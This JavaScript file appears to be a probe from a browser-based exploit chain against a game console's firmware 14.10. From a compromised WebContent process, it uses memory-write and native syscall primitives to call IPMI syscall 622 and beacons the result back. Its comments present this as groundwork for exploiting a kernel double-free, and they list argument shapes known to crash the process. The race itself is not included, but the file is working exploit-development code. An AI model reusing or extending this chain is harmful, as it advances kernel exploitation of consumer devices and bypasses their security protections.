// sys622 reachability from WebContent on 14.10 -- READ-ONLY, one call.
//
// WHY: the IPMI H5 double-free is one of two kernel leads in the upstream README, and its
// own plan says of the syscall: "KRECON didn't test it" and "provided syscall 622 itself is
// not filtered pre-dispatch (untested)". Nobody has ever called 622 from WebContent. If it
// is filtered, the lead is closed for the browser without a single race being written.
//
// WHAT THIS CALLS: the exact shape of upstream's probe 241a (probes/phase17_new_vectors/
// 241a_sys622_layout.lua), which ran on a 14.10 game process without incident:
//     ipmimgr_call(cmd=0x100, sub=0, buf, extra=0, size=0x40, 0)   -- syscall 622
// In that capture (PID 242) this returned 0 with buf[0]=0x8002004E (an IPMI status, auth
// required) and the rest of the buffer untouched.
//
// SAFETY, from the same probe's header and findings/SYSCALL_PRESENCE_14_10.md:
//   - 622 "kills on six zeros". Never call it with zero arguments.
//   - the size travels in ARG5 and must be <= 0x40; a size in the wrong slot killed every
//     call in the earlier sweep. It is passed as a Number literal here, not computed.
//   - cmd 0x400..0x493 "kills whenever the copyin from arg3 succeeds" -- so those commands
//     are NOT issued. Only cmd 0x100 is.
//   - arg3 must point at a mapped, writable buffer: allocated from the stage arena.
//
// WHAT IT DOES NOT DO: connect, disconnect, or anything in the H5 sequence. One status
// query. No race, no free, no write outside our own buffer.
//
// ROUND MECHANICS (boot.js): each round's plan runs back to back; a call's return value is
// readable only in the NEXT round, as POC_PREV[1] (POC_PREV[0] is the harness getpid).
//   r0: the call.           r1: read the return and buf[0..8], beacon IPMI_SUM.
// At most 12 rounds per run; this uses 2.
//
// READING THE RESULT (ret is read as an unsigned 64-bit BigInt):
//   ret == 0                       handler dispatched from WebContent; buf[0] carries the status
//   ret == 0xffffffffffffffff      -1: refused. Compare with errno via the errno target if
//                                  needed: ENOSYS (78) = no handler for this process;
//                                  EPERM (1) = sandbox; EINVAL (22) = argument rejected
//   ret == 0xdeadbeefdeadbeef      the chain did not execute (harness sentinel)
//   process dies                   the call is lethal from WebContent in this shape
// Re-assignable globals only; the result is reported, never interpreted as more than it is.
function ipmi622_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 2;

  if (!globalThis.IPMI) {
    globalThis.IPMI = { SYS: 622, CMD: 0x100, SIZE: 0x40, ret: null };
    const K = globalThis.IPMI;
    K.buf = malloc(0x200);
    for (let i = 0; i < 0x200; i += 4) write32(K.buf + i, 0xdeadbeef);
  }
  const K = globalThis.IPMI;

  if (r === 0) {
    // Beacon the exact call BEFORE issuing it. If this shape turns out to be lethal from
    // WebContent, the process dies inside the call and no result beacon can be sent -- the
    // only record of what was attempted is this line. Logged on the host, not read back.
    beacon('IPMI_CALL', 'sys=622|cmd=0x100|sub=0|size=0x40|extra=0|buf=0x' + K.buf.toString(16));
    flush_beacons();
    return [{ rax: K.SYS, address: T.syscall_wrapper, args: [K.CMD, 0, K.buf, 0, K.SIZE, 0], tag: 'ipmi_status' }];
  }
  if (r === 1) {
    const P = globalThis.POC_PREV || [];
    const raw = (typeof P[1] === 'bigint') ? P[1] : null;
    const base = native_context.stage.backing;
    const u32 = off => stage_view.getUint32(K.buf - base + off, true);
    let hex = '';
    for (let o = 0; o < 0x10; o += 4) hex += u32(o).toString(16).padStart(8, '0') + (o < 0xc ? ',' : '');
    beacon('IPMI_SUM', 'ret=' + (raw === null ? 'na' : '0x' + raw.toString(16)) +
      '|buf0_10=' + hex + '|touched=' + (u32(0) !== 0xdeadbeef ? 1 : 0) + '|done=1');
    flush_beacons();
    return [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  }
  globalThis.POC_ROUNDS = 1;
  return [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
}

function ipmi622_done() {
  return (globalThis.POC_ROUND || 0) >= 1;
}

var poc_run = ipmi622_run;
var poc_done = ipmi622_done;
